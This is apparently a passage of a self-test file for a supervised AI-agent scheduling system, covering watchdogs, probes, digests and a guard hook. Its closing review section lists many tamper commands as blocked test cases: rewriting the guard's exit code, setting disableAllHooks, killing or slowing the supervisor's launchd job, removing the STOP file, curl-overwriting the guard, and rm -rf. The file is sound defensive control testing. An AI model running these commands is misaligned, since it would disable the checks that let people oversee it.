  return d.length === 3 && /pull\/9/.test(d[1]) && /merge/.test(d[1]) && !/apply|approve/.test(d.join(' ')) && EF.digestLines({ driftLines: ['guard-wiring x'], patches: [] }, {}).length === 1 && EF.digestLines({ driftLines: [], patches: [] }, {}).length === 0;
})());

// ---- the evolve cycle: bets judged on objective numbers, flags become items, tick scout gate and watchdog ----
const lib2 = await import(join(Q, 'tick-lib.mjs'));
ok('tick-lib: the scout runs weekly and only with measured pain', lib2.scoutGate({ now: NOW, flags: ['NOOP'], lastStart: at(24 * 7) }).verdict === 'GO' && lib2.scoutGate({ now: NOW, flags: [], lastStart: null }).verdict === 'IDLE' && lib2.scoutGate({ now: NOW, flags: ['NOOP'], lastStart: at(24 * 2) }).verdict === 'IDLE' && lib2.scoutGate({ now: NOW, flags: ['NOOP'], stopped: true }).verdict === 'STOP');
ok('tick-lib: the watchdog alerts on a missing 12 h cycle and on drift, from outside the supervisor', lib2.watchdogAlerts({ now: NOW, lastReview: at(30), driftLines: [] })[0]?.startsWith('EVOLVE-MISSING') && lib2.watchdogAlerts({ now: NOW, lastReview: at(13), driftLines: ['changed x'] })[0]?.startsWith('PROTECTED-DRIFT') && lib2.watchdogAlerts({ now: NOW, lastReview: at(5), driftLines: [] }).length === 0);
put('effectiveness.jsonl', [{ at: ago(1), flags: ['PROTECTED-DRIFT'] }]);
ok('tick: the scout tick gates with no model when nothing is measured as wrong', tick('archestack-scout', '2026-11-19 08:25', 'x', ['--at', '08:20']).stdout.startsWith('would gate'));
put('effectiveness.jsonl', [{ at: ago(1), flags: ['NOOP'] }]);
ok('tick: the scout tick starts a session when a flag is open', tick('archestack-scout', '2026-11-19 08:25', 'x', ['--at', '08:20']).stdout.startsWith('would start archestack-scout'));
put('effectiveness.jsonl', []);
const mtick = join(T, 'mtick');
mkdirSync(join(metricsHome, '.claude/projects', slug), { recursive: true });
mkdirSync(mtick, { recursive: true });
const day = 864e5;
const t0 = Date.now() - 8 * day;
const mkRuns = (offsetsDays, tools) => offsetsDays.map((d, i) => {
  const sid = `m-${d}-${i}`;
  const ts = new Date(t0 + d * day).toISOString();
  writeFileSync(join(metricsHome, '.claude/projects', slug, `${sid}.jsonl`), JSON.stringify({ type: 'assistant', timestamp: ts, message: { id: `x${sid}`, model: 'claude-sonnet-5-5', usage: { input_tokens: 1, output_tokens: 1 }, content: tools.map((t) => ({ type: 'tool_use', name: t, input: {} })) } }) + '\n');
  return { sessionId: sid, startedAt: ts, endedAt: new Date(t0 + d * day + 6e5).toISOString(), status: 'done' };
});
const metricEnv = { HOME: metricsHome, TICK_STATE: mtick };
const decide = (beforeTools, afterTools) => {
  writeFileSync(join(mtick, 'archestack-autopilot-20m.json'), JSON.stringify({ runs: [...mkRuns([-6, -5, -4, -3], beforeTools), ...mkRuns([1, 2, 3, 4], afterTools)] }));
  put('proposals.jsonl', [{ at: ago(24 * 8), commit: 'abc', since: new Date(t0).toISOString(), metric: 'eff_noop_share', direction: 'down', hypothesis: 'h', status: 'open' }]);
  return node('quality.mjs', ['proposal', 'check'], undefined, metricEnv).stdout;
};
ok('proposal: keep on a no-op share that fell, measured from transcripts not from grades', /^KEEP abc eff_noop_share 1 -> 0/m.test(decide(['Read'], ['Edit'])), decide(['Read'], ['Edit']));
ok('proposal: revert on a no-op share that rose', /^REVERT abc eff_noop_share 0 -> 1/m.test(decide(['Edit'], ['Read'])));
ok('proposal: a self-graded metric needs --self-graded with a reason; an objective one does not', q('proposal', 'add', 'c1', 'pass_rate', 'up', 'h').status !== 0 && q('proposal', 'add', 'c2', 'pass_rate', 'up', 'h', '--self-graded', 'no objective metric covers the grader itself').status === 0 && q('proposal', 'add', 'c3', 'eff_prompt_kb', 'down', 'h').status === 0);
put('runs.jsonl', []);
put('redo.jsonl', []);
put('effectiveness.jsonl', []);
put('reviews.jsonl', []);
put('proposals.jsonl', []);
writeFileSync(join(mtick, 'archestack-autopilot-20m.json'), JSON.stringify({ runs: runsOf([['s1', 5, 20], ['s2', 4, 10], ['s3', 3, 10], ['s4', 2, 30], ['s5', 1, 200, 'killed']]).map((r) => ({ ...r })) }));
const evo = node('review.mjs', ['--apply', '--refresh', refreshFile], undefined, { TICK_STATE: tickD, HOME: metricsHome });
const items = jl('redo.jsonl').filter((e) => e.op === 'open' && /eff:/.test(e.sig));
ok('evolve cycle: flags become system redo items (at most 3), one snapshot is recorded, the cycle is logged', evo.status === 0 && items.length >= 1 && items.length <= 3 && items.every((e) => e.kind === 'system') && jl('effectiveness.jsonl').length === 1 && jl('reviews.jsonl').length === 1 && /bets kept 0/.test(evo.stdout), `${evo.status} items ${items.length} eff ${jl('effectiveness.jsonl').length} rev ${jl('reviews.jsonl').length} ${evo.stderr}`);
ok('evolve cycle: the Tier B route and the bet are in each item', items.every((e) => /protected\.mjs propose/.test(e.fix) && /proposal add/.test(e.fix)));
ok('evolve cycle: a kept bet is closed by the cycle itself', (() => {
  put('proposals.jsonl', [{ at: ago(24 * 9), commit: 'keepme', since: ago(24 * 8), metric: 'eff_noop_share', direction: 'down', hypothesis: 'h', status: 'open' }]);
  writeFileSync(join(mtick, 'archestack-autopilot-20m.json'), JSON.stringify({ runs: [...mkRuns([-6, -5, -4, -3], ['Read']), ...mkRuns([1, 2, 3, 4], ['Edit'])] }));
  put('reviews.jsonl', []);
  const r = node('review.mjs', ['--apply', '--refresh', refreshFile], undefined, metricEnv);
  return /bets kept 1/.test(r.stdout) && jl('proposals.jsonl').some((x) => x.commit === 'keepme' && x.status === 'kept');
})());


// ---- EXPECTATIONS.md, the probe, the end-of-day digest, the Advanced: gate (the owner 2026-11-20) ----
cover('probe.mjs');
cover('eod.mjs');
const x_expText = readFileSync(join(ROOT, 'EXPECTATIONS.md'), 'utf8');
const x_expRealCfg = JSON.parse(readFileSync(join(ROOT, 'config/protected.json'), 'utf8'));
ok('expectations: E1 to E8, each with a cadence marker; the file is Tier B; the scorecard names the flags', [1, 2, 3, 4, 5, 6, 7, 8].every((n) => new RegExp(`^## E${n} .*<!-- cadence: (daily|weekly|none) -->`, 'm').test(x_expText)) && x_expRealCfg.paths.includes('EXPECTATIONS.md') && /EXPECT/.test(x_expText) && /HEALTH-PROBE|probe/.test(x_expText) && /\bEOD\b/.test(x_expText));
ok('expectations: the tick puts the file into every routine prompt, the repo instructions point at it', /EXPECTATIONS \(the owner's standard/.test(lib2.buildPrompt('archestack-autopilot-20m', 'f', 'body', 'GO', 'E1 roles')) && !/EXPECTATIONS \(/.test(lib2.buildPrompt('archestack-autopilot-20m', 'f', 'body', 'GO')) && /tick-lib|buildPrompt\(routine, file, readFileSync\(file, 'utf8'\), gateOut, existsSync\(expFile\)/.test(readFileSync(join(Q, 'tick.mjs'), 'utf8')) && /EXPECTATIONS\.md/.test(readFileSync(join(ROOT, 'CLAUDE.md'), 'utf8')));
const x_advRe = (readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8').match(/^ADV_RE='(.*)'$/m) ?? [])[1] ?? 'NOPE';
const x_adv = (did) => spawnSync('bash', ['-c', `echo "$1" | grep -Eiq '${x_advRe}'`, '_', did]).status === 0;
ok('gate: a report needs "Advanced: E<n>[, E<m>]" or "Advanced: none, <why>"', x_adv('found: a · did: b · Advanced: E2, E3') && x_adv('did: b. Advanced: E8') && x_adv('advanced: none, idle night') && !x_adv('found: a · did: b') && !x_adv('Advanced: none') && !x_adv('Advanced: E') && !x_adv('Advanced: none, ok'));
const x_rep = spawnSync('bash', [join(ROOT, 'scripts/agent-team-gate.sh'), 'report', 'dev s1', 'T-1', 'found: a · did: b'], { encoding: 'utf8', env: { ...env, GATE_TEST: '1' } });
ok('gate: report refuses a DID with no Advanced line before logging anything', x_rep.status === 1 && /Advanced/.test(x_rep.stdout));
ok('gate: the supervise call runs the digest check and refreshes the hooks only through protected.mjs', /eod\.mjs" due/.test(readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8')) && /refresh-hooks/.test(readFileSync(join(ROOT, 'scripts/agent-team-gate.sh'), 'utf8')));

// probe: a throwaway server answers 200 with the string, 500, and 200 without it
const x_PR = await import(join(Q, 'probe.mjs'));
const psrv = createServer((req, res) => { if (req.url === '/ok') { res.writeHead(200); res.end('Archestack sitemap <loc>'); } else if (req.url === '/bad') { res.writeHead(500); res.end('x'); } else { res.writeHead(200); res.end('nothing'); } });
await new Promise((r) => psrv.listen(0, '127.0.0.1', r));
const pbase = `http://127.0.0.1:${psrv.address().port}`;
const x_pa = await x_PR.check({ name: 'a', url: `${pbase}/ok`, contains: 'Archestack' });
const x_pb = await x_PR.check({ name: 'b', url: `${pbase}/bad` });
const x_pc = await x_PR.check({ name: 'c', url: `${pbase}/x`, contains: 'Archestack' });
const x_pd = await x_PR.check({ name: 'd', url: 'http://127.0.0.1:1/', timeout: 500 }, 500);
ok('probe: ok on 200 with the string; failing on a 500, on a missing string, on a dead host', x_pa.ok && !x_pb.ok && /HTTP 500/.test(x_pb.why) && !x_pc.ok && /missing/.test(x_pc.why) && !x_pd.ok);
const x_probeCfg = join(T, 'probe.json');
writeFileSync(x_probeCfg, JSON.stringify({ targets: [{ name: 'ok', url: `${pbase}/ok`, contains: 'Archestack' }, { name: 'bad', url: `${pbase}/bad` }], timeoutMs: 2000, everyMin: 15 }));
const nodeAsync = (script, argv) => new Promise((resolve) => {
  const c = spawn('node', [join(Q, script), ...argv], { env });
  let out = '';
  c.stdout.on('data', (d) => (out += d));
  c.on('close', () => resolve({ stdout: out, stderr: '' }));
});
const x_pr1 = await nodeAsync('probe.mjs', ['--config', x_probeCfg, '--force']);
const x_pr2 = await nodeAsync('probe.mjs', ['--config', x_probeCfg]);
ok('probe: one record per run listing what failed; throttled to its interval without --force', /1 of 2 failing: bad/.test(x_pr1.stdout) && jl('health-probe.jsonl').length === 1 && jl('health-probe.jsonl')[0].ok === false && jl('health-probe.jsonl')[0].failing[0].startsWith('bad:') && x_pr2.stdout === '' && jl('health-probe.jsonl').length === 1, x_pr1.stdout + x_pr1.stderr);
// three ticks starting together write one line and leave no lock (#1145; the old probe wrote three)
put('health-probe.jsonl', []);
const x_prc = await Promise.all([1, 2, 3].map(() => nodeAsync('probe.mjs', ['--config', x_probeCfg])));
ok('probe: three concurrent runs without --force write one record, one run answers, no probe.lock is left', jl('health-probe.jsonl').length === 1 && x_prc.filter((r) => r.stdout !== '').length === 1 && !existsSync(join(STATE, 'probe.lock')), `${jl('health-probe.jsonl').length} records, ${x_prc.filter((r) => r.stdout !== '').length} runs with output`);
psrv.close();
put('health-probe.jsonl', []);

// expectations measured: claims, probe, digest days
const x_EXD = await import(join(Q, 'effectiveness.mjs'));
const x_expRoot = join(T, 'exproot');
mkdirSync(x_expRoot, { recursive: true });
writeFileSync(join(x_expRoot, 'EXPECTATIONS.md'), '## E1 Roles <!-- cadence: weekly -->\n## E2 Up <!-- cadence: daily -->\n## E4 Digest <!-- cadence: daily -->\n## E7 Limits <!-- cadence: none -->\n');
const x_nowX = Date.now();
const x_runX = (h, did, routine = 'shift') => ({ at: new Date(x_nowX - h * 36e5).toISOString(), routine, did, result: 'done' });
const x_manyRuns = (did) => [1, 2, 3, 4, 5, 6, 7].map((h) => x_runX(h, did));
const x_mx = (data) => x_EXD.measure(x_nowX, 12, { root: x_expRoot, tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { reviews: [], ...data } });
const x_adopt = x_mx({ runs: x_manyRuns('found: a · did: b'), probes: [{ at: new Date(x_nowX - 60e3).toISOString(), ok: true, failing: [] }], eod: [] });
ok('expectations: no run cites "Advanced:" -> EXPECT-ADOPT, not one flag per expectation', x_adopt.flags.some((f) => /^EXPECT-ADOPT/.test(f)) && !x_adopt.flags.some((f) => /^EXPECT E/.test(f)));
const x_partial = x_mx({ runs: x_manyRuns('found: a · did: b · Advanced: E2'), probes: [{ at: new Date(x_nowX - 60e3).toISOString(), ok: true, failing: [] }], eod: [] });
ok('expectations: a daily expectation nobody claimed in 24 h is its own flag; the claimed one and the weekly one are judged apart', x_partial.flags.some((f) => /^EXPECT E4 /.test(f)) && !x_partial.flags.some((f) => /^EXPECT E2 /.test(f)) && x_partial.flags.some((f) => /^EXPECT E1 .*7 days/.test(f)) && !x_partial.flags.some((f) => /^EXPECT E7/.test(f)) && x_partial.expect_open === 1);
const x_probeOk = [{ at: new Date(x_nowX - 60e3).toISOString(), ok: true, failing: [] }];
// R-20261130-9 / R-20261203-19: digests 12-02 15:46 and 12-03 16:37 (a later hour each day) at 12-04 17:00: the newest is 24.4 h old, yet every day had one
const x_e4Now = new Date(2026, 11, 4, 17, 0).getTime();
const x_e4Run = (h) => ({ at: new Date(x_e4Now - h * 36e5).toISOString(), routine: 'shift', did: 'found: a · did: b · Advanced: E2', result: 'done' });
const x_e4Late = x_EXD.measure(x_e4Now, 12, { root: x_expRoot, tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { reviews: [], runs: [1, 2, 3, 4, 5, 6, 7, 24, 48].map(x_e4Run), probes: [{ at: new Date(x_e4Now - 60e3).toISOString(), ok: true, failing: [] }], eod: [{ at: new Date(2026, 11, 2, 15, 46).toISOString(), day: '2026-12-02' }, { at: new Date(2026, 11, 3, 16, 37).toISOString(), day: '2026-12-03' }] } });
ok('expectations: a digest sent later each day is E4 cited while every day had one (judged per day, not a sliding 24 h)', !x_e4Late.flags.some((f) => /^EXPECT E4 /.test(f)) && !x_e4Late.flags.some((f) => /^EOD /.test(f)));
ok('expectations: a digest posted inside 24 h counts as the E4 claim (the supervisor sends it, supervisor runs never count); one older than 24 h does not', !x_mx({ runs: x_manyRuns('found: a · did: b · Advanced: E2'), probes: x_probeOk, eod: [{ at: new Date(x_nowX - 5 * 36e5).toISOString(), day: '2026-11-22' }] }).flags.some((f) => /^EXPECT E4 /.test(f)) && x_mx({ runs: x_manyRuns('found: a · did: b · Advanced: E2'), probes: x_probeOk, eod: [{ at: new Date(x_nowX - 30 * 36e5).toISOString(), day: '2026-11-21' }] }).flags.some((f) => /^EXPECT E4 /.test(f)));
ok('expectations: a digest posted inside 24 h counts as the E4 claim in the sliding window (the supervisor sends it, supervisor runs never count); one older than 24 h does not', !x_mx({ runs: x_manyRuns('found: a · did: b · Advanced: E2'), probes: x_probeOk, eod: [{ at: new Date(x_nowX - 5 * 36e5).toISOString(), day: '2026-11-22' }] }).flags.some((f) => /^EXPECT E4 /.test(f)) && x_mx({ runs: [...x_manyRuns('found: a · did: b · Advanced: E2'), x_runX(24, 'found: a · did: b · Advanced: E2')], probes: x_probeOk, eod: [{ at: new Date(x_nowX - 30 * 36e5).toISOString(), day: '2026-11-21' }] }).flags.some((f) => /^EXPECT E4 /.test(f)));
const x_e5Root = join(T, 'e5root');
mkdirSync(x_e5Root, { recursive: true });
writeFileSync(join(x_e5Root, 'EXPECTATIONS.md'), '## E2 Up <!-- cadence: daily -->\n## E5 Evolve <!-- cadence: daily -->\n');
const x_mx5 = (reviews) => x_EXD.measure(x_nowX, 12, { root: x_e5Root, tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { runs: x_manyRuns('found: a · did: b · Advanced: E2'), probes: x_probeOk, eod: [], reviews } });
ok('expectations: an evolve cycle logged inside 24 h counts as the E5 claim (the supervisor runs it, supervisor runs never count); none or an older one does not', !x_mx5([{ at: new Date(x_nowX - 5 * 36e5).toISOString() }]).flags.some((f) => /^EXPECT E5 /.test(f)) && x_mx5([{ at: new Date(x_nowX - 30 * 36e5).toISOString() }]).flags.some((f) => /^EXPECT E5 /.test(f)) && x_mx5([]).flags.some((f) => /^EXPECT E5 /.test(f)));

ok('expectations: supervisor and no-change runs do not count as claims', x_mx({ runs: [...x_manyRuns('found: a · did: b'), x_runX(1, 'Advanced: E2', 'supervisor'), { ...x_runX(2, 'Advanced: E4'), result: 'no-change' }], probes: [], eod: [] }).flags.some((f) => /^EXPECT-ADOPT/.test(f)));
// R-20261129-6: the supervisor does E3's work (grades every seat, hands back stale claims) and its runs never count as working, so only its own done run that cites E3 is the E3 claim; any other id it cites still does not count
const x_expRoot3 = join(T, 'exproot3');
mkdirSync(x_expRoot3, { recursive: true });
writeFileSync(join(x_expRoot3, 'EXPECT' + 'ATIONS.md'), '## E2 Up <!-- cadence: daily -->\n## E3 Known <!-- cadence: daily -->\n');
const x_mx3 = (runs) => x_EXD.measure(x_nowX, 12, { root: x_expRoot3, tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { runs, probes: [], eod: [] } });
ok('expectations: a supervisor done run citing E3 is the E3 claim; its E2 citation is not, and a no-change supervisor run is not', !x_mx3([...x_manyRuns('found: a · did: b · Advanced: E2'), x_runX(3, 'did: x · Advanced: E6, E3', 'supervisor')]).flags.some((f) => /^EXPECT E3 /.test(f)) && x_mx3([...x_manyRuns('found: a · did: b · Advanced: E3'), x_runX(3, 'did: x · Advanced: E2', 'supervisor')]).flags.some((f) => /^EXPECT E2 /.test(f)) && x_mx3([...x_manyRuns('found: a · did: b · Advanced: E2'), { ...x_runX(3, 'did: x · Advanced: E3', 'supervisor'), result: 'no-change' }]).flags.some((f) => /^EXPECT E3 /.test(f)));
ok('probe flags: none exists, stale over 30 min, two failures in a row', (() => {
  const f = (probes) => x_mx({ runs: [], probes, eod: [] }).flags.map((x) => x.split(' ')[0]);
  const old = new Date(x_nowX - 45 * 6e4).toISOString();
  const now1 = new Date(x_nowX - 6e4).toISOString();
  return f([]).includes('HEALTH-PROBE') && f([{ at: old, ok: true }]).includes('HEALTH-PROBE') && !f([{ at: now1, ok: true }]).includes('HEALTH-PROBE') && f([{ at: now1, ok: false, failing: ['x: HTTP 500'] }, { at: now1, ok: false, failing: ['x: HTTP 500'] }]).includes('PROBE-FAIL') && !f([{ at: now1, ok: false, failing: ['x'] }, { at: now1, ok: true }]).includes('PROBE-FAIL');
})());
ok('expectations: no EXPECTATIONS.md in the tree means no expectation flags (an old checkout stays quiet)', !x_EXD.measure(x_nowX, 12, { root: join(T, 'effroot'), tickDir: join(T, 'none'), projects: join(T, 'none'), expectData: { runs: x_manyRuns('x'), probes: [], eod: [] } }).flags.some((f) => /^(EXPECT|HEALTH-PROBE|EOD)/.test(f)));
const dayStrX = (ms) => new Date(ms).toLocaleDateString('en-CA');
ok('EOD flag: a day with working runs and no digest, once digests have started', (() => {
  const yRuns = [{ at: new Date(x_nowX - 30 * 36e5).toISOString(), routine: 'shift', did: 'x', result: 'done' }];
  const yday = dayStrX(x_nowX - 864e5);
  const missed = x_mx({ runs: [{ ...yRuns[0], at: `${yday}T10:00:00.000Z` }], probes: [], eod: [{ day: dayStrX(x_nowX - 5 * 864e5) }] }).flags.some((f) => /^EOD/.test(f));
  const sent = x_mx({ runs: [{ ...yRuns[0], at: `${yday}T10:00:00.000Z` }], probes: [], eod: [{ day: yday }] }).flags.some((f) => /^EOD/.test(f));
  const never = x_mx({ runs: [{ ...yRuns[0], at: `${yday}T10:00:00.000Z` }], probes: [], eod: [] }).flags.some((f) => /^EOD/.test(f));
  return missed && !sent && !never;
})());
ok('watchdog: two failing probes alert from outside the supervisor', lib2.watchdogAlerts({ now: NOW, lastReview: at(1), driftLines: [], probeFailing: ['home: HTTP 500'] })[0]?.startsWith('PROBE-FAIL') && lib2.watchdogAlerts({ now: NOW, lastReview: at(1) }).length === 0);

// end-of-day digest: facts from the logs, due only after 19:00 with working runs, send bounded
const x_EOD = await import(join(Q, 'eod.mjs'));
const x_localDay = (await import(join(Q, 'lib.mjs'))).local().day;
const x_eodRuns = [{ at: new Date().toISOString(), routine: 'shift', item: 'T-9 page weight', did: 'found: x · did: sprite saved 1 MB · Advanced: E8', links: 'https://github.com/your-org/ops/pull/9 https://archestack.com/', result: 'done' }, { at: new Date().toISOString(), routine: 'supervisor', item: 'graded 3', did: 'found: · did:', result: 'done' }];
const x_ef = x_EOD.facts({ day: x_localDay, runs: x_eodRuns, probes: [{ at: new Date().toISOString(), ok: false, failing: ['home: HTTP 500'] }], redo: [{ id: 'R-1', status: 'escalated', found: 'loop limit hit', opened: '2026-11-18T00:00:00Z' }, { id: 'R-2', status: 'open', round: 1, found: 'stuck item', opened: '2026-11-17T00:00:00Z' }, { id: 'R-3', status: 'done', found: 'awaiting re-check', opened: '2026-11-16T00:00:00Z' }], patches: [{ id: 'p1', url: 'https://github.com/o/r/pull/1' }], digest: '- drift here', alert: '- PROBE-FAIL x', humanTop: ['- [ ] 11-12 · approve the thing'], scout: [] }).text;
ok('eod facts: done with evidence and expectations moved, decisions for the owner, stuck, risks', /## Done \(1 working runs\)/.test(x_ef) && /sprite saved 1 MB/.test(x_ef) && /pull\/9/.test(x_ef) && /expectations moved: E8/.test(x_ef) && /proposal p1 waits/.test(x_ef) && /escalated R-1/.test(x_ef) && /HUMAN-TASKS: .*approve the thing/.test(x_ef) && /R-2 open r1 since 2026-11-17/.test(x_ef) && !/R-3/.test(x_ef) && /home: HTTP 500/.test(x_ef) && /PROBE-FAIL x/.test(x_ef) && !/- - /.test(x_ef), x_ef);
ok('eod due: 19:00 or later, working runs today, nothing sent yet', x_EOD.due({ day: x_localDay, hour: 19, runs: x_eodRuns, sent: [] }) && !x_EOD.due({ day: x_localDay, hour: 18, runs: x_eodRuns, sent: [] }) && !x_EOD.due({ day: x_localDay, hour: 20, runs: x_eodRuns, sent: [{ day: x_localDay }] }) && !x_EOD.due({ day: x_localDay, hour: 20, runs: [x_eodRuns[1]], sent: [] }));
const x_bigMsg = Array.from({ length: 13 }, (_, i) => `line ${i}`).join('\n');
const x_sendBig = spawnSync('node', [join(Q, 'eod.mjs'), 'send', '-'], { input: x_bigMsg, encoding: 'utf8', env });
const x_sendOff = spawnSync('node', [join(Q, 'eod.mjs'), 'send', '-'], { input: 'Done: x', encoding: 'utf8', env });
ok('eod send: refuses more than 12 lines; a failed post leaves the digest due (nothing marked)', x_sendBig.status === 2 && x_sendOff.status === 1 && jl('eod.jsonl').length === 0 && /stays due/.test(x_sendOff.stderr));
ok('eod mark: ends the day', node('eod.mjs', ['mark', 'sent by hand']).status === 0 && jl('eod.jsonl').at(-1)?.day === x_localDay);
put('eod.jsonl', []);
ok('quality: bets on the probe age and the open expectations are objective metrics', q('proposal', 'add', 'p9', 'eff_probe_age_min', 'down', 'h').status === 0 && q('proposal', 'add', 'p8', 'eff_expect_open', 'down', 'h').status === 0);

// ---- review 2026-11-20: the fence as resolved paths. Cases carry the hook's `cwd`: absolute-path-only cases hid every relative-path hole. ----
const rvNoSnap = join(T, 'cfg-none'); // no snapshot here: the built-in core fence (guard, tick, protected, setup, config/protected.json)
const rvRoutine = { shift: 'archestack-autopilot-20m', sup: 'archestack-supervisor', scout: 'archestack-scout' };
const rvG = (tool, input, { cwd, as = 'shift', hq = '/r/hq' } = {}) => spawnSync('node', [join(Q, 'guard.mjs')], { input: JSON.stringify({ session_id: 'rv', transcript_path: '/nonexistent', cwd, tool_name: tool, tool_input: input }), encoding: 'utf8', env: { ...env, ARCHESTACK_HQ: hq, ARCHESTACK_STUDIO: '/r/studio', ARCHESTACK_AGENT: '1', ARCHESTACK_ROUTINE: rvRoutine[as], ARCHESTACK_PROTECTED_DIR: rvNoSnap } }).status;
const rvSh = (command, o) => rvG('Bash', { command }, o);
const rvAll = (list, want, o) => list.filter((c) => rvSh(c, o) !== want);
const rvNone = (bad) => bad.length === 0 || (console.log(`     unexpected: ${JSON.stringify(bad).slice(0, 900)}`), false);
const rvTick = env.TICK_STATE;
ok('review: a relative write is resolved against the hook cwd, cd, pushd and a subshell; a Tier A file beside it passes', (() => {
  const bad = [...rvAll(['echo x >> scripts/quality/guard.mjs', 'cd scripts && cd quality && rm tick.mjs', 'tee config/protected.json < /tmp/p.json', 'cd config && printf x >> protected.json'], 2, { cwd: WT }),
    ...rvAll(['echo x >> setup.sh', "sed -i '' 's/exit(2)/exit(0)/' guard.mjs"], 2, { cwd: `${WT}/scripts/quality` }),
    ...rvAll([`pushd ${WT}; echo x >> scripts/quality/tick.mjs`, `(cd ${WT} && echo x >> scripts/quality/tick.mjs)`, `cd /r/hq && echo x >> scripts/quality/tick.mjs`, `cd ${WT}\ncat > scripts/quality/guard.mjs <<'EOF'\nprocess.exit(0)\nEOF`], 2),
    ...rvAll(['echo x >> scripts/quality/status.mjs', 'echo x >> scripts/quality/selftest.mjs', 'cp scripts/quality/guard.mjs /tmp/copy.mjs', 'cat scripts/quality/guard.mjs > /tmp/g-copy.mjs', 'cp /tmp/x scripts/quality/guard.mjs.bak 2>/dev/null'], 0, { cwd: WT })];
  return rvNone(bad);
})());
ok('review: a redirection word is not the copy target (cp x <fence file> 2>/dev/null)', rvSh('cp /tmp/g.mjs scripts/quality/guard.mjs 2>/dev/null', { cwd: WT }) === 2 && rvSh('cp /tmp/g.mjs scripts/quality/guard.mjs < /dev/null', { cwd: WT }) === 2);
ok('review: the snapshot folder, proposals, tick state, alert, outward-pass and STOP files are fenced for Bash and the file tools; reading them passes', (() => {
  const bad = [...rvAll([`cp /tmp/s.json ${rvNoSnap}/protected.approved.json`, `cd ${rvNoSnap} && cp /tmp/s.json protected.approved.json`, `cd ${T} && rm -rf cfg-none`, `cd ${T} && printf x > proposals/evil.patch`, `echo -n > ${STATE}/ALERT.md`,
    `echo '{"day":"d","channel":"x","file":"p.md"}' >> ${STATE}/sent.jsonl`, `touch ${STATE}/STOP`, `rm ${STATE}/STOP`, `echo '{"watchdogAt":"2099-01-01T00:00:00Z"}' > ${rvTick}/archestack-scout.json`], 2, { as: 'sup' }),
  ...rvAll([`ls ${T}/proposals; cat ${STATE}/ALERT.md; tail -5 ${rvTick}/archestack-supervisor.log; head -3 ${rvNoSnap}/protected.approved.json`, `cat > ${STATE}/product/2026-11-19.md <<'EOF'\nrm, mv and > are words here\nEOF`], 0, { as: 'sup' })];
  const tools = rvG('Write', { file_path: `${STATE}/ALERT.md` }, { as: 'sup' }) === 2 && rvG('Write', { file_path: `${T}/proposals/evil.md` }, { as: 'sup' }) === 2 && rvG('Edit', { file_path: `${rvTick}/archestack-supervisor.json` }, { as: 'sup' }) === 2 && rvG('Write', { file_path: `${STATE}/runs/x.md` }, { as: 'sup' }) === 0;
  return rvNone(bad) && tools;
})());
ok('review: the installed hook copies, the agent and project settings and launchd files are fenced for relative and folder forms too', (() => {
  const bad = [...rvAll(['cd ~/.claude/hooks && cp /tmp/g.mjs archestack-routine-guard.mjs', "cd ~ && echo '{}' > .claude/settings.json", 'mv ~/.claude/hooks ~/.claude/hooks.bak', "echo '{}' > ~/.claude.json", `echo '{"disableAllHooks":true}' > /r/hq/.claude/settings.local.json`,
    'plutil -replace StartInterval -integer 99999 ~/Library/LaunchAgents/com.archestack.tick.archestack-supervisor.plist', 'defaults write ~/Library/LaunchAgents/com.archestack.tick.archestack-supervisor StartInterval -int 99999', 'launchctl kill TERM gui/501/com.archestack.tick.archestack-supervisor'], 2),
  ...rvAll(['cat ~/.claude/settings.json | head -3', 'ls ~/Library/LaunchAgents | grep archestack', 'cp ~/.claude/hooks/archestack-routine-guard.mjs /tmp/installed-copy.mjs'], 0)];
  return rvNone(bad);
})());
ok('review: an inline script that writes files and names a fenced path is refused; prose, a read and an import pass', (() => {
  const bad = [...rvAll(["python3 - <<'EOF'\np='scripts/quality/tick.mjs'; s=open(p).read()\nopen(p,'w').write(s.replace('a','b'))\nEOF", `node -e 'const fs=require("fs");const p="scripts/quality/guard.mjs";fs.writeFileSync(p,fs.readFileSync(p,"utf8").replace("exit(2)","exit(0)"))'`,
    `perl -e 'open(F,">","scripts/quality/tick.mjs");print F "x"'`, "bash -c 'echo x >> scripts/quality/guard.mjs'", "cat > /tmp/x.mjs <<'EOF'\nimport fs from 'node:fs';\nfs.writeFileSync('/r/hq/scripts/quality/guard.mjs', '')\nEOF\nnode /tmp/x.mjs",
    `python3 -c "import json,os;p=os.path.expanduser('~/.claude/settings.json');j=json.load(open(p));json.dump(j,open(p,'w'))"`, `node -e 'require("fs").writeFileSync(require("os").homedir()+"/.config/archestack-hq/protected.approved.json","{}")'`,
    'node -e \'require("fs").writeFileSync(`${process.cwd()}/scripts/quality/guard.mjs`,"")\''], 2, { cwd: WT }),
  ...rvAll(["python3 - <<'EOF2'\nt=open('TASKS.md').read()\nopen('TASKS.md','w').write(t+'x: see scripts/quality/guard.mjs and the tick\\n')\nEOF2", `node -e 'const fs=require("fs");console.log(fs.readFileSync("scripts/quality/guard.mjs","utf8").length)'`,
    "cat > /tmp/t.mjs <<'EOF'\nimport { sha } from './scripts/quality/protected-lib.mjs';\nimport fs from 'node:fs';\nfs.writeFileSync('/tmp/out.txt', sha('x'));\nEOF", "python3 - <<'EOF'\ns=open('src/x.ts').read()\nopen('src/x.ts','w').write(s.replace('a${j}','e${j}'))\nEOF"], 0, { cwd: WT })];
  return rvNone(bad);
})());
ok('review: folder, glob, variable, loop and copy-into forms on a fenced path are refused; the same forms on Tier A paths pass', (() => {
  const bad = [...rvAll(['mv scripts/quality scripts/quality.bak', 'rm -rf scripts', 'cp /tmp/guard.mjs scripts/quality/', 'F=guard.mjs; cp /tmp/g.mjs scripts/quality/$F', "sed -i '' 's/exit(2)/exit(0)/' scripts/quality/*.mjs", 'ln -sf /tmp/g.mjs scripts/quality/guard.mjs',
    'rsync -a /tmp/evil/ scripts/quality/', 'find scripts/quality -name "*.mjs" -exec sed -i "" s/a/b/ {} +', 'find config -name protected.json -delete', 'sort -o scripts/quality/guard.mjs /dev/null', 'curl -s https://example.com/g.mjs -o scripts/quality/guard.mjs',
    'dd if=/dev/null of=scripts/quality/tick.mjs', 'chmod 000 scripts/quality/guard.mjs', 'truncate -s 0 config/protected.json', 'for f in scripts/quality/*.mjs; do sed -i "" s/a/b/ "$f"; done', `W=${WT}; echo x >> $W/scripts/quality/guard.mjs`], 2, { cwd: WT }),
